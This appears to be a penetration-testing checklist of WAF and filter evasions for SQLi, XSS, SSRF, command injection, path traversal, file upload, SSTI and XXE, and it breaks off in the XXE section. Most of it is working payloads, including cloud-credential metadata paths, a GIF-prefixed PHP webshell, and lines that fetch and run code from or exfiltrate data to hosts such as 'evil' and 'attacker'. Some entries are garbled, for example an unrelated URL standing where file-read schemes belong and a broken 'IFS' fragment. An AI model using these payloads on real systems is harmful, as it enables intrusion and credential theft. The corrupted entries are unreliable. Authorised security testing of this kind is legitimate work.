<!-- status: done -->
## WEB-ACP-02 · WAF / filter evasions by class {#web-acp-02}

> <span class="tag">`[AdvWebPentestChecklist]`</span> · Apply when a filter/WAF blocks the base payload. Also see [WAF & Filter Bypass](#web-hunt-54). **Verbatim — lab only.**

> ⚠ **Lab / authorised use only — can modify data, run code, bypass auth, or disrupt service.** Benign proof only; never run in production.

### SQLi evasion
<span class="tag">`[AdvWebPentestChecklist]`</span>

~~~~text
When a SQL injection payload gets blocked (403 / WAF page / scrubbed).  Benign proof only — prove and stop.
 P2 Inline comments between keywords
 WHEN: You send UNION SELECT and get a 403 / "request blocked". The WAF matches the keyword.
In Burp Repeater, take the blocked payload and split EACH flagged keyword with /**/ (an empty SQL comment the DB ignores but the WAF rule doesn't expect).
If that still blocks, use MySQL versioned comments /!50000UNION/ — MySQL executes the content, most WAFs treat it as a comment.
Combine with case (step in "Case variation") if a single trick isn't enough.
 BLOCKED: UNION SELECT 1,2,3-- -
 EVADED: UNI//ON SEL//ECT 1,2,3-- -   |   /!50000UNION/ /!50000SELECT/ 1,2,3-- -
 WHY IT WORKS: The WAF rule looks for the literal token UNION/SELECT; the comment breaks the token while the DB parser still reads it as one keyword.
 CONFIRM: The 403 turns into a normal 200 / DB response (or your boolean/time payload now works).
 P2 Case variation
 WHEN: A keyword-signature WAF with case-sensitive rules.
Randomize the case of every SQL keyword in the payload.
Use Burp Intruder with a case-permutation list, or just hand-edit in Repeater.
 BLOCKED: union select
 EVADED: uNiOn SeLeCt   |   SeLeCt ... FrOm
 WHY IT WORKS: Some rule sets match fixed-case strings; SQL keywords are case-insensitive to the DB.
 CONFIRM: Payload reaches the DB (error/boolean/time signal returns).
 P2 Whitespace alternates / comment-as-space
 WHEN: The WAF keys on spaces around keywords, or strips the space.
Replace each space with a different whitespace byte the DB accepts: %09 (tab), %0a (newline), %0b, %0c, %a0.
Or replace the space with /**/ where a separator is required.
URL-encode them so they survive to the backend.
 BLOCKED: SELECT * FROM users
 EVADED: SELECT%09*%0aFROM%0busers   |   SELECT//*//FROM/**/users
 WHY IT WORKS: The DB tokenizer treats tab/newline as whitespace; the WAF's space-based pattern misses it.
 CONFIRM: Query executes normally through the filter.
 P2 Encoding ladder (single → double → unicode)
 WHEN: A WAF that decodes once at the edge but the app decodes again.
URL-encode the payload once; if blocked, double-URL-encode just the keywords (%2553ELECT → %53ELECT → SELECT).
Try unicode/overlong (%u0053ELECT) and char-by-char.
Works only when the app decodes MORE times than the WAF.
 BLOCKED: ' OR 1=1-- -
 EVADED: %2527%20OR%201%3D1--%20-   (double-encoded)   |   %u0053ELECT
 WHY IT WORKS: The edge WAF decodes N times and sees gibberish; the app decodes N+1 times and reconstructs the attack.
 CONFIRM: Payload fires after the app's extra decode pass.
 P2 Logical-operator swap (AND/OR → && / || / XOR)
 WHEN: The WAF filters the words AND and OR first.
Replace OR with || , AND with && (URL-encode || as %7C%7C).
For time-based through a strict WAF, use the XOR construct in a header or cookie where inspection is weaker.
 BLOCKED: 1 OR 1=1
 EVADED: 1||1   |   0'XOR(if(now()=sysdate(),sleep(5),0))XOR'Z
 WHY IT WORKS: WAF signatures target the keywords AND/OR; the symbolic/XOR forms evaluate the same to the DB.
 CONFIRM: Boolean/time differential appears.
 P2 Scientific / hex literals + string concat
 WHEN: Value or quote filters block your strings/numbers.
Express strings as hex: 'admin' → 0x61646d696e.
Build strings with CONCAT/CHAR to avoid quotes: CONCAT(CHAR(97),CHAR(100),CHAR(109),CHAR(105),CHAR(110)).
Numbers as 1.0e1 / 0x1 when numeric filters trip.
 BLOCKED: name='admin'
 EVADED: name=0x61646d696e   |   name=CONCAT(CHAR(97),CHAR(100)...)
 WHY IT WORKS: No quotes or literal keyword strings reach the WAF — only hex/char function calls it doesn't flag.
 CONFIRM: Comparison still matches admin at the DB.
 P2 Buffer / junk prefix (size-capped WAF)
 WHEN: The WAF only inspects the first N KB of the body.
Prepend a large junk string (e.g. 8–16 KB of A's or a long comment) before the real payload.
Push the injection past the WAF's inspection-size cap; the app still reads the whole body.
 EVADED: <10KB of A's> ' OR 1=1-- -
 WHY IT WORKS: Many WAFs cap how much body they parse for performance; bytes beyond the cap are unexamined.
 CONFIRM: Payload beyond the cap executes.
 P2 HTTP parameter pollution (split the payload)
 WHEN: The WAF inspects each parameter value separately.
Split the payload across duplicate params: id=1/&id=/UNION SELECT...
The backend concatenates duplicate params (ASP/others) into the full attack; each half alone is benign to the WAF.
 BLOCKED: id=1 UNION SELECT ...
 EVADED: id=1/&id=/UNION//SELECT//...
 WHY IT WORKS: Per-parameter inspection never sees the whole payload; server-side concatenation reassembles it.
 CONFIRM: Reassembled query runs.
 P2 Content-type switch (form → JSON/XML)
 WHEN: WAF rules are written for form-encoded bodies.
Resend the same request as JSON (Content-Type: application/json) or XML.
Use Burp's Content-Type Converter; move the injectable field into the new grammar.
 BLOCKED: POST ... id=' OR 1=1
 EVADED: Content-Type: application/json  {"id":"' OR 1=1-- -"}
 WHY IT WORKS: The WAF parser for one grammar doesn't apply its rules to another body format.
 CONFIRM: Injection reaches the DB via the JSON/XML path.
 P2 Alternate client / legacy API
 WHEN: The main app is WAF'd; a mobile/dev/legacy endpoint hits the same DB.
From recon, find /api/v1/, mobile, GraphQL, or legacy hosts that reach the same backend.
Send the un-encoded payload there — often no WAF in front.
 BLOCKED: https://www.target/search?q=' OR 1=1  (403)
 EVADED: https://api.target/v1/legacy?q=' OR 1=1-- -  (no WAF)
 WHY IT WORKS: WAF coverage is often scoped to the primary app, not every host/endpoint.
 CONFIRM: Same injection works unfiltered on the sibling endpoint.
 P2 Out-of-band (when in-band is blocked)
 WHEN: Responses are scrubbed but the DB can make outbound connections.
Use a DB OOB primitive: MySQL LOAD_FILE('\\OOB\x'), MSSQL xp_dirtree '\\OOB\x', Oracle UTL_HTTP.
Point it at your Burp Collaborator / interactsh host; confirm the callback.
 BLOCKED: (blind, response filtered)
 EVADED: '; EXEC master..xp_dirtree '\\OOB\x'--
 WHY IT WORKS: Even with in-band blocked, a DNS/HTTP callback proves execution out-of-band.
 CONFIRM: OOB server logs a hit from the target.
~~~~

### XSS evasion
<span class="tag">`[AdvWebPentestChecklist]`</span>

~~~~text
When your XSS payload is filtered, encoded, or hits a CSP.  Benign proof only — prove and stop.
 P2 Break the exact context first
 WHEN: Your canary reflects but <script> is stripped.
Inject a unique canary (bbr1337) and find where it lands: HTML body, attribute, inside <script>, URL, or event handler.
Pick the payload that breaks THAT context — don't spray <script> everywhere.
Body → <svg/onload=...>; quoted attr → "> then a tag; JS string → '-alert(1)-' ; href → javascript:.
 BLOCKED: <script>alert(1)</script>  (stripped)
 EVADED: body: <svg/onload=confirm(document.domain)>   attr: "><svg onload=...>
 WHY IT WORKS: Filters usually target <script>; context-appropriate tags/handlers slip through.
 CONFIRM: confirm(document.domain) fires in a real browser.
 P2 Tag/attribute case & no-script events
 WHEN: <script> and on-handlers in lowercase are blocked.
Mix case: <ScRiPt> / oNloAd.
Use handlers that don't need a click: onfocus+autofocus, ontoggle on <details open>, onpointerover.
Try rarely-filtered tags: <svg>, <math>, <marquee>.
 BLOCKED: <img src=x onerror=alert(1)>
 EVADED: <svg/onload=alert(1)>   |   <details open ontoggle=alert(1)>
 WHY IT WORKS: Denylists enumerate known tags/handlers; alternates and case variants aren't listed.
 CONFIRM: Dialog fires without user interaction.
 P2 Encoding & entity tricks
 WHEN: Angle brackets/quotes are HTML-encoded on output in one context but not another.
Try HTML entities in attribute context: javascript: for javascript:.
Unicode/fullwidth where the sink normalizes: ＜svg.
Double-encode when the value is decoded twice.
 BLOCKED: javascript:alert(1)
 EVADED: javascript:alert(1)   |   \u003csvg onload=...
 WHY IT WORKS: The sink decodes the entity/unicode after the filter ran.
 CONFIRM: Script executes after decode.
 P2 No-parentheses / no-backtick exec
 WHEN: ( ) or backticks are filtered.
Use throw+onerror: onerror=alert;throw 1.
Template-less exec: setTimeout('alert\u00281\u0029').
Property access: top'al'+'ert'.
 BLOCKED: alert(1)
 EVADED: onerror=alert;throw document.domain   |   top'ale'+'rt'
 WHY IT WORKS: Parser executes the function reference without the filtered literal.
 CONFIRM: Alert still pops.
 P2 atob / eval / String.fromCharCode
 WHEN: Keywords like alert/document are filtered.
Base64 the payload and decode at runtime: eval(atob('YWxlcnQoMSk=')).
Or String.fromCharCode(97,108,101,114,116,40,49,41).
 BLOCKED: alert(document.cookie)
 EVADED: eval(atob('...'))   |   eval(String.fromCharCode(...))
 WHY IT WORKS: The filtered keywords never appear literally; they're reconstructed at runtime.
 CONFIRM: Code runs after decode.
 P2 Known polyglot (one payload, many contexts)
 WHEN: You don't yet know the exact context.
Drop a polyglot that executes in several contexts at once; narrow down from where it fires.
Classic: jaVasCript:/-//*\/'/"/**/(/* */oNcliCk=alert() )//
 BLOCKED: (unknown context)
 EVADED: jaVasCript:/-//*\/'/"/**/(/* */oNcliCk=alert() )//
 WHY IT WORKS: The polyglot is valid in attribute, JS-string, and HTML contexts simultaneously.
 CONFIRM: It fires in at least one — tells you the real context.
 P1 CSP bypass — allow-listed JSONP / gadget
 WHEN: Inline is blocked by CSP but a host on the allow-list is usable.
Read the CSP; find a script-src host that serves a JSONP endpoint or a framework (AngularJS).
Load code via its callback / template gadget.
See the Client-Side → CSP bypass page for the full tree.
 BLOCKED: <script>alert(1)</script>  (CSP blocks inline)
 EVADED: <script src=//allowed-host/jsonp?callback=alert(1)>
 WHY IT WORKS: CSP trusts the allow-listed host; its JSONP/gadget runs your code from a trusted origin.
 CONFIRM: Script executes under the CSP.
 P2 base-uri / dangling-markup when JS is blocked
 WHEN: Strict CSP, no JS execution possible.
Inject <base href=//attacker/> to hijack relative script loads (if base-uri missing).
Or dangling-markup: <img src='//you? to exfil the rest of the page (incl. CSRF token).
<form action=//you> to steal submitted creds if form-action is loose.
 BLOCKED: (no JS allowed)
 EVADED: <base href=//attacker/>   |   <img src='//attacker/log?html=
 WHY IT WORKS: You still land impact (token/cred exfil, relative-script hijack) without running JS.
 CONFIRM: Token/markup reaches your server.
 P2 Mutation / sanitizer bypass (DOMPurify et al.)
 WHEN: Output is sanitized by a library.
Check the sanitizer + version; use a known mXSS/mutation bypass for that version.
Namespace confusion (<svg><style> / MathML) often mutates after sanitization.
 BLOCKED: <img src=x onerror=alert(1)>  (stripped by sanitizer)
 EVADED: <svg><style>{{version-specific mutation}}</style></svg>
 WHY IT WORKS: The browser re-parses (mutates) the sanitized DOM into something executable.
 CONFIRM: Payload executes post-sanitization.
 P2 Reflected in JS string — break out
 WHEN: Your input lands inside a <script> var x='HERE'.
Close the string + statement: '; then your code, then //.
If quotes are escaped, use a backslash to neutralize the escape, or </script> to break out of the block entirely.
 BLOCKED: var x='INPUT';
 EVADED: '; confirm(document.domain)//   |   </script><svg onload=...>
 WHY IT WORKS: You escape the JS string/context and inject executable code.
 CONFIRM: Dialog fires.
~~~~

### SSRF evasion
<span class="tag">`[AdvWebPentestChecklist]`</span>

~~~~text
When the SSRF target is blocked by an allow-list / deny-list.  Benign proof only — prove and stop.
 P2 Alternate IP encodings for 127.0.0.1 / 169.254.169.254
 WHEN: The deny-list blocks literal 127.0.0.1 / localhost.
Try decimal (2130706433), octal (0177.0.0.1), hex (0x7f000001), and shorthand (127.1).
For cloud metadata, the same for 169.254.169.254 (2852039166).
IPv6: [::1], [::ffff:127.0.0.1].
 BLOCKED: http://127.0.0.1/
 EVADED: http://2130706433/   |   http://0177.0.0.1/   |   http://127.1/
 WHY IT WORKS: The filter string-matches the dotted form; the OS resolver accepts the numeric forms to the same IP.
 CONFIRM: Internal response / OOB callback returns.
 P2 DNS rebinding / attacker domain → internal
 WHEN: Only hostnames are allowed; IPs are blocked.
Point a domain you control at a public IP for the WAF check, then flip its DNS to 127.0.0.1/169.254.169.254 (rebinding services: 1u.ms, rebind).
Or use a domain that already resolves internal (nip.io: 169.254.169.254.nip.io).
 BLOCKED: http://169.254.169.254/
 EVADED: http://169-254-169-254.nip.io/   |   rebinding host
 WHY IT WORKS: The validation and the actual fetch resolve the name at different times/to different IPs.
 CONFIRM: Metadata/internal content returns.
 P2 Parser confusion (@, #, \ before the host)
 WHEN: The app validates the host part naively.
Use http://allowed.com@169.254.169.254/ (everything before @ is userinfo).
http://169.254.169.254#@allowed.com, backslashes http://allowed.com@evil, and //evil.
Different URL parsers disagree on which part is the host.
 BLOCKED: http://allowed.com/
 EVADED: http://allowed.com@169.254.169.254/   |   http://169.254.169.254#.allowed.com
 WHY IT WORKS: The validator reads allowed.com as host; the HTTP client connects to the real host after @.
 CONFIRM: Request hits the internal host.
 P2 30x redirect to internal
 WHEN: The initial URL must be external/allow-listed.
Point the param at a URL on YOUR server that 302-redirects to http://169.254.169.254/...
The app follows the redirect server-side to the internal target.
 BLOCKED: http://169.254.169.254/  (blocked)
 EVADED: http://attacker/r → 302 → http://169.254.169.254/latest/meta-data/
 WHY IT WORKS: Only the first URL is validated; the server follows the redirect without re-checking.
 CONFIRM: Internal/metadata content returns via the redirect.
 P1 Cloud metadata specifics (IMDSv2 / GCP / Azure)
 WHEN: You have SSRF and want cloud creds.
AWS IMDSv1: GET http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>.
IMDSv2: first PUT /latest/api/token with X-aws-ec2-metadata-token-ttl-seconds:21600, then send the token header — only works if the SSRF lets you set headers.
GCP: http://metadata.google.internal/computeMetadata/v1/ with header Metadata-Flavor: Google.
Azure: http://169.254.169.254/metadata/instance?api-version=2021-02-01 with header Metadata:true.
 EVADED: AWS creds path, or GCP/Azure with the required header
 WHY IT WORKS: Cloud metadata endpoints expose IAM creds; IMDSv2/GCP/Azure need a specific header you must be able to inject.
 CONFIRM: IAM creds / instance metadata returned (read-only proof, then STOP).
 P2 Scheme switch (gopher:// dict:// https://app.notion.com)
 WHEN: HTTP is filtered or you need to talk to a non-HTTP service.
https://app.notion.com to read local files; dict:// to probe Redis/Memcached; gopher:// to send arbitrary bytes (Redis/SMTP) with gopherus.
Confirm with an OOB callback when blind.
 BLOCKED: http://127.0.0.1:6379/
 EVADED: gopher://127.0.0.1:6379/_<redis-commands>   |   dict://127.0.0.1:6379/info
 WHY IT WORKS: Non-HTTP schemes reach internal services the HTTP deny-list didn't consider.
 CONFIRM: Service responds / OOB callback.
 P2 Blocked word in the path → encode
 WHEN: A filter blocks 'metadata' or 'latest' substrings.
URL-encode or double-encode the path segments.
Mix case where the backend path is case-insensitive.
 BLOCKED: /latest/meta-data/
 EVADED: /%6c%61%74%65%73%74/meta-data/   |   /latest/%6d%65%74%61-data/
 WHY IT WORKS: The substring filter misses the encoded form; the server decodes it.
 CONFIRM: Metadata path reached.
 P2 Trailing dot / case / added port
 WHEN: Host allow-list is an exact string match.
Add a trailing dot: 169.254.169.254. (still resolves).
Add an explicit port :80, uppercase the host, or add extra sub-labels.
 BLOCKED: 169.254.169.254
 EVADED: 169.254.169.254.   |   169.254.169.254:80
 WHY IT WORKS: DNS/host normalization accepts these; the exact-match allow/deny-list doesn't.
 CONFIRM: Internal host reached.
 P2 Confirm blind SSRF via OOB
 WHEN: No response is reflected.
Point the fetch at your interactsh/Collaborator host.
A hit that shows the TARGET's source IP/UA (not a browser) = server-side fetch = SSRF confirmed.
 BLOCKED: (blind)
 EVADED: http://<your-oob-host>/ssrf-probe
 WHY IT WORKS: A server-side callback from the target's egress IP proves the SSRF even with no reflected response.
 CONFIRM: OOB server logs a request from the target.
~~~~

### Command-injection evasion
<span class="tag">`[AdvWebPentestChecklist]`</span>

~~~~text
When OS-command injection characters are filtered.  Benign proof only — prove and stop.
 P2 Alternate separators
 WHEN: ; and && are blocked.
Try | , || , newline %0a, %0d, and a backgrounding & .
On Windows try & and | ; command substitution $(cmd) / cmd.
 BLOCKED: 127.0.0.1; id
 EVADED: 127.0.0.1%0aid   |   127.0.0.1|id   |   127.0.0.1$(id)
 WHY IT WORKS: Shells accept many command separators; the filter only listed a few.
 CONFIRM: Command output (or OOB) returns.
 P2 No-space tricks
 WHEN: Spaces are stripped/blocked.
Use {IFS} , IFS$9 , or a tab %09 instead of space.
Brace expansion: {cat,/etc/passwd}.
 BLOCKED: cat /etc/passwd
 EVADED: cat${IFS}/etc/passwd   |   {cat,/etc/passwd}
 WHY IT WORKS: $IFS and brace expansion produce the space at shell-eval time, after the filter.
 CONFIRM: Command runs with the needed argument.
 P2 Glob / wildcard for blocked paths
 WHEN: The literal /etc/passwd or /bin/ is filtered.
Use globs the shell expands: /e?c/p?sswd , /???/??t , /b??/c?t.
Hussein's trick: /e?c/?asswd , /e*c/*asswd.
 EVADED: cat /e?c/??ss?d   |   /???/c?t /e*c/*asswd
 WHY IT WORKS: The shell glob expands to the real path after passing the substring filter.
 CONFIRM: File contents returned.
 P2 Quote / backslash insertion inside keywords
 WHEN: A command name like 'cat' or 'wget' is blocked.
Break the word with quotes or backslash the shell drops: c'a't , w\get , "id".
Works because the shell removes empty quotes/backslashes before exec.
 BLOCKED: wget http://evil/x
 EVADED: w'g'et http://evil/x   |   c\at /etc/passwd
 WHY IT WORKS: Shell quote-removal reassembles the command name after the filter failed to match it.
 CONFIRM: Command executes.
 P2 Base64 / encoded command
 WHEN: The payload content is inspected.
echo <base64> | base64 -d | sh , or bash -c "$(echo <b64>|base64 -d)".
Keeps the real command out of the request.
 BLOCKED: curl http://evil/x|sh
 EVADED: echo Y3VybCBodHRwOi8vZXZpbC94fHNo|base64 -d|sh
 WHY IT WORKS: The literal command never appears; it's decoded and run at the shell.
 CONFIRM: Command runs.
 P2 Blind → OOB / time
 WHEN: No output is reflected.
OOB: nslookup <marker>.oob-host , curl http://oob/$(whoami).
Time: inject sleep 5 / ping -c 5 127.0.0.1 and measure the delay (≥3 reps).
 BLOCKED: (blind)
 EVADED: 127.0.0.1;nslookup $(whoami).oob-host   |   127.0.0.1;sleep 5
 WHY IT WORKS: OOB callback (with exfil in the subdomain) or a repeatable delay proves execution.
 CONFIRM: OOB hit or consistent time delay.
 P2 Argument/option injection
 WHEN: Only a filename/URL is allowed (no obvious separator).
Inject extra flags the downstream tool honors: e.g. a value starting with - becomes an option.
Classic: PHP mail() 5th arg -X/-O, curl -o, tar --checkpoint-action=exec.
 BLOCKED: file=report.pdf
 EVADED: file=-oReport /tmp/x   |   email=... (sendmail -X injection)
 WHY IT WORKS: The value is passed as a CLI argument; a leading dash turns data into an option/flag.
 CONFIRM: The injected option takes effect.
 P2 Content-type / alternate endpoint
 WHEN: The web path is WAF'd.
Resend as JSON/XML or via a mobile/legacy endpoint reaching the same handler.
Re-test the separator tree there.
 BLOCKED: POST host=127.0.0.1;id  (403)
 EVADED: JSON body {"host":"127.0.0.1;id"} on /api/legacy
 WHY IT WORKS: WAF coverage/grammar differs per endpoint and content-type.
 CONFIRM: Injection runs unfiltered.
Use
𝐼
𝐹
𝑆
,
IFS,IFS$9 , or a tab %09 instead of space.
~~~~

### Path-traversal evasion
<span class="tag">`[AdvWebPentestChecklist]`</span>

~~~~text
When ../ is filtered or normalized.  Benign proof only — prove and stop.
 P2 Encoding the dots and slashes
 WHEN: Literal ../ is stripped.
URL-encode: %2e%2e%2f ; double-encode: %252e%252e%252f ; mixed %2e%2e/.
16-bit unicode / overlong UTF-8: %c0%ae%c0%ae%c0%af (old servers).
 BLOCKED: ../../etc/passwd
 EVADED: %2e%2e%2f%2e%2e%2fetc/passwd   |   %252e%252e%252f...   |   ..%c0%af..%c0%afetc/passwd
 WHY IT WORKS: The filter matches the literal ../ ; the server decodes the encoded form after the check.
 CONFIRM: File above the web root is returned.
 P2 Nested / stripped-sequence bypass
 WHEN: The app strips ../ ONCE (non-recursively).
Use ....// or ..././ — after one strip of ../ , a valid ../ remains.
Repeat the nesting to reach the depth you need.
 EVADED: ....//....//etc/passwd   |   ..././..././etc/passwd
 WHY IT WORKS: A single non-recursive removal of ../ leaves another ../ behind.
 CONFIRM: Traversal succeeds.
 P2 Absolute path / drive letter
 WHEN: Relative traversal is blocked but absolute paths aren't.
Try a bare absolute path: /etc/passwd , https://app.notion.com.
Windows: C:\windows\win.ini , \UNC\share.
 BLOCKED: ../../../../etc/passwd
 EVADED: /etc/passwd   |   C:\windows\win.ini
 WHY IT WORKS: Some handlers accept an absolute path directly, no traversal needed.
 CONFIRM: File returned.
 P2 Null byte / extension append (legacy)
 WHEN: The app appends a forced extension (e.g. .html).
Old PHP/Java: %00 truncates (file=../../etc/passwd%00).
Or add a query/fragment the server ignores for file resolution: ...passwd%23.png , ...passwd?.png.
 BLOCKED: file=../../etc/passwd  (server adds .html)
 EVADED: file=../../etc/passwd%00   |   ...passwd%23
 WHY IT WORKS: The null byte or ignored suffix stops the forced extension from applying.
 CONFIRM: Raw file returned.
 P2 Required-prefix traversal
 WHEN: The path must start with an allowed folder (e.g. /var/www/).
Start inside the allowed dir then traverse out: /var/www/../../etc/passwd.
Satisfies the prefix check, then climbs out.
 BLOCKED: /etc/passwd  (must start /var/www/)
 EVADED: /var/www/images/../../../../etc/passwd
 WHY IT WORKS: The prefix validation passes; the ../ sequence escapes afterwards.
 CONFIRM: File outside the allowed dir returned.
 P2 Read source via php://filter (LFI)
 WHEN: You can include but output is executed, not shown.
Wrap with php://filter to base64 the source: php://filter/convert.base64-encode/resource=config.php.
Decode locally to read the source + secrets.
 BLOCKED: ?page=config.php  (executes, shows nothing)
 EVADED: ?page=php://filter/convert.base64-encode/resource=config.php
 WHY IT WORKS: The filter wrapper returns the file's bytes base64'd instead of executing it.
 CONFIRM: Base64 source (with DB creds) returned.
 P2 Confirm & escalate to config
 WHEN: A traversal/LFI works — don't stop at /etc/passwd.
Read the framework config to discover routes/secrets: WEB-INF/web.xml, web.config, .env, settings.py, config.php.
Use those secrets/routes to find the real bug.
 BLOCKED: /etc/passwd
 EVADED: /WEB-INF/web.xml   |   /.env   |   /proc/self/environ
 WHY IT WORKS: Config files turn a file-read into creds/routes → bigger impact.
 CONFIRM: Config/secrets read (benign proof), then report.
~~~~

### File-upload evasion
<span class="tag">`[AdvWebPentestChecklist]`</span>

~~~~text
When an upload filter blocks your file.  Benign proof only — prove and stop.
 P2 Double / alternate extension
 WHEN: Only images are allowed by extension.
Try shell.php.jpg , shell.jpg.php , shell.php.;.jpg , shell.pHp.
On IIS: shell.aspx;.jpg , shell.asp;.png (semicolon trick).
Alt executable exts: .phtml .php5 .pht (PHP), .cer .asa (IIS/classic ASP).
 BLOCKED: shell.php  (blocked)
 EVADED: shell.php.jpg   |   shell.phtml   |   shell.aspx;.jpg
 WHY IT WORKS: The validator checks the wrong extension segment; the server executes the real one.
 CONFIRM: Uploaded file executes when requested.
 P2 Content-Type spoof
 WHEN: The server trusts the Content-Type header.
Keep the .php name but set Content-Type: image/jpeg (or image/png) on the multipart part.
Combine with magic-byte prefix (next).
 BLOCKED: Content-Type: application/x-php  (blocked)
 EVADED: Content-Type: image/jpeg  (filename shell.php)
 WHY IT WORKS: MIME check reads the attacker-controlled header, not the real bytes.
 CONFIRM: File accepted and executes.
 P2 Magic-byte / polyglot prefix
 WHEN: The server checks file signature (magic bytes).
Prepend a valid image header: GIF89a; then your <?php ?> code.
Or embed PHP in EXIF of a real JPEG (\xFF\xD8\xFF).
File passes getimagesize() yet runs as code.
 BLOCKED: <?php system($_GET[c]); ?>
 EVADED: GIF89a<?php system($_GET[c]);?>   |   JPEG with PHP in EXIF Comment
 WHY IT WORKS: The magic-byte check sees a valid image; the PHP engine still executes the embedded code.
 CONFIRM: Requesting the file runs the code.
 P2 Case / trailing chars / null byte
 WHEN: Exact-string extension denylist.
shell.PHP , shell.Php , trailing space/dot shell.php. , shell.php%20.
Legacy null byte: shell.php%00.jpg.
 BLOCKED: shell.php  (denied)
 EVADED: shell.pHp   |   shell.php.   |   shell.php%00.jpg
 WHY IT WORKS: Case/trailing-byte variants dodge the exact denylist; the OS normalizes them back.
 CONFIRM: File stored as executable.
 P2 Path traversal in filename
 WHEN: Uploads go to a non-exec dir.
Put ../ in the filename to write outside the upload dir (into a web-exec path): filename="../../shell.php".
Or overwrite a config/.htaccess.
 BLOCKED: filename="shell.php"
 EVADED: filename="../../public/shell.php"
 WHY IT WORKS: A traversal in the stored filename moves the file into an executable location.
 CONFIRM: File lands where it runs.
 P2 .htaccess / web.config upload
 WHEN: You can upload but can't execute .php there.
Upload a .htaccess that makes .jpg run as PHP: AddType application/x-httpd-php .jpg.
IIS: upload a web.config with a handler mapping.
Then upload shell.jpg and hit it.
 BLOCKED: shell.php  (not executed in upload dir)
 EVADED: .htaccess: AddType application/x-httpd-php .jpg  +  shell.jpg
 WHY IT WORKS: You reconfigure the directory so a benign extension executes.
 CONFIRM: shell.jpg now runs as PHP.
 P2 Confirm with a benign marker
 WHEN: You got a file uploaded — prove exec safely.
Upload <?php echo 'bbr-'.md5(1); ?> (no system calls).
Request it; a unique marker in the response = code execution.
STOP — report; hand weaponization to the tester.
 BLOCKED: (full webshell)
 EVADED: <?php echo 'bbr-'.md5(1); ?>
 WHY IT WORKS: A benign echo proves RCE without touching the system.
 CONFIRM: Marker string appears in the response.
~~~~

### SSTI evasion
<span class="tag">`[AdvWebPentestChecklist]`</span>

~~~~text
When template-injection syntax is filtered.  Benign proof only — prove and stop.
 P2 Confirm engine with a polyglot
 WHEN: You suspect SSTI but don't know the engine.
Inject ${77} {{77}} <%=77%> #{77} {77} and see which returns 49.
Narrow: {{7*'7'}} → 7777777 = Jinja2/Twig; 49 = others.
 BLOCKED: {{7*7}}  (filtered)
 EVADED: ${77}   |   #{77}   |   {77}
 WHY IT WORKS: Different engines use different delimiters; one of them evaluates.
 CONFIRM: The expression renders as 49 (or 7777777).
 P2 Attribute/dunder traversal (Jinja2)
 WHEN: {{config}} or os is blocked.
Walk the object graph: {{''.class.mro[1].subclasses()}} to find a useful class.
Reach os via cycler/joiner globals: {{cycler.init.globals.os.popen('id').read()}}.
 BLOCKED: {{config.items()}}  (blocked)
 EVADED: {{cycler.init.globals.os.popen('id').read()}}
 WHY IT WORKS: The payload reaches os through object internals, avoiding the filtered keyword.
 CONFIRM: Command output rendered.
 P2 String concat / attr() to dodge word filters
 WHEN: Words like os / system / class are filtered.
Build the attribute name from pieces: {{''['clas'+'s']}}.
Jinja attr filter: {{(request|attr('application'))}} / |attr(''+'class'+'').
 BLOCKED: {{''.class}}  (word 'class' blocked)
 EVADED: {{''['cla'+'ss']}}   |   {{''|attr('cla'+'ss')}}
 WHY IT WORKS: The filtered word never appears literally; it's concatenated at eval time.
 CONFIRM: Traversal proceeds.
 P2 Twig / Freemarker / Velocity gadgets
 WHEN: Engine is Twig/Freemarker/Velocity, not Jinja.
Twig: {{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}.
Freemarker: <#assign e='freemarker.template.utility.Execute'?new()>${e('id')}.
Velocity: #set($e=...) runtime exec gadget.
 BLOCKED: {{7*7}} works but Jinja gadget fails
 EVADED: Twig/Freemarker/Velocity engine-specific RCE gadget (above)
 WHY IT WORKS: Each engine has its own RCE path; use the one that matches the confirmed engine.
 CONFIRM: Benign command (id) output returns.
 P2 Encoding / whitespace in the expression
 WHEN: The delimiters {{ }} are filtered.
Try spacing {{ 7*7 }}, newline, or the engine's alternate delimiters.
URL/unicode-encode where the template is built from decoded input.
 BLOCKED: {{7*7}}
 EVADED: {{ 77 }}   |   {%print(77)%}
 WHY IT WORKS: Alternate delimiter/whitespace forms evade the literal {{ filter.
 CONFIRM: Expression still evaluates.
 P2 Benign proof then STOP
 WHEN: You have SSTI → RCE.
Prove with id / whoami echoed back, or an OOB callback.
Do NOT run destructive commands; hand weaponization to the tester.
 BLOCKED: (RCE gadget)
 EVADED: ...popen('id').read()   |   OOB: ...popen('nslookup bbr.oob')
 WHY IT WORKS: A benign command/OOB proves RCE without impact.
 CONFIRM: Command output / OOB hit.
~~~~

### XXE evasion
<span class="tag">`[AdvWebPentestChecklist]`</span>

~~~~text
When XML external-entity payloads are blocked or blind.  Benign proof only — prove and stop.
 P2 Parameter entities (when general entities are blocked)
 WHEN: <!ENTITY ... SYSTEM ...> in the body is filtered.
Use parameter entities (%): define them in the DTD and reference inside another entity.
Needed when the parser blocks direct general-entity file reads.
 BLOCKED: <!ENTITY x SYSTEM "https://app.notion.com">
 EVADED: <!ENTITY % p SYSTEM "https://app.notion.com"> ... %p;
 WHY IT WORKS: Parameter entities are processed differently and dodge filters on general entities.
 CONFIRM: File content returned / reflected.
 P2 Out-of-band (blind XXE)
 WHEN: The file content isn't reflected.
Host an external DTD on your server that reads a file into a parameter entity and exfils it to your host.
Reference it: <!ENTITY % dtd SYSTEM "http://you/evil.dtd"> %dtd;.
Confirm the callback.
 BLOCKED: (blind)
 EVADED: <!ENTITY % dtd SYSTEM "http://you/evil.dtd"> %dtd;
 WHY IT WORKS: The external DTD exfiltrates the file to your server out-of-band.
 CONFIRM: Your server receives the file content.
 P2 php://filter to read PHP source
 WHEN: File read works but you want PHP source.
SYSTEM "php://filter/convert.base64-encode/resource=/var/www/config.php".
Decode the base64 locally.
 BLOCKED: https://app.notion.com  (executes/blank)
 EVADED: php://filter/convert.base64-encode/resource=config.php
 WHY IT WORKS: The wrapper returns bytes instead of executing, revealing source + secrets.
 CONFIRM: Base64 source returned.
 P2 Content-type / SVG / DOCX upload XXE
 WHEN: No obvious XML endpoint.
Many parsers sit behind file uploads (SVG, DOCX/XLSX, SAML, SOAP, RSS) — inject the DTD there.
Change Content-Type to application/xml on a JSON endpoint; some parse both.
 BLOCKED: (no XML endpoint visible)
 EVADED: Malicious SVG/DOCX with the XXE DTD; or Content-Type: application/xml
 WHY IT WORKS: XML parsers hide inside file formats and alternate content-types.
 CONFIRM: File read / OOB callback from the hidden parser.
 P2 Encoding the DTD
 WHEN: The literal <!ENTITY / SYSTEM is filtered.
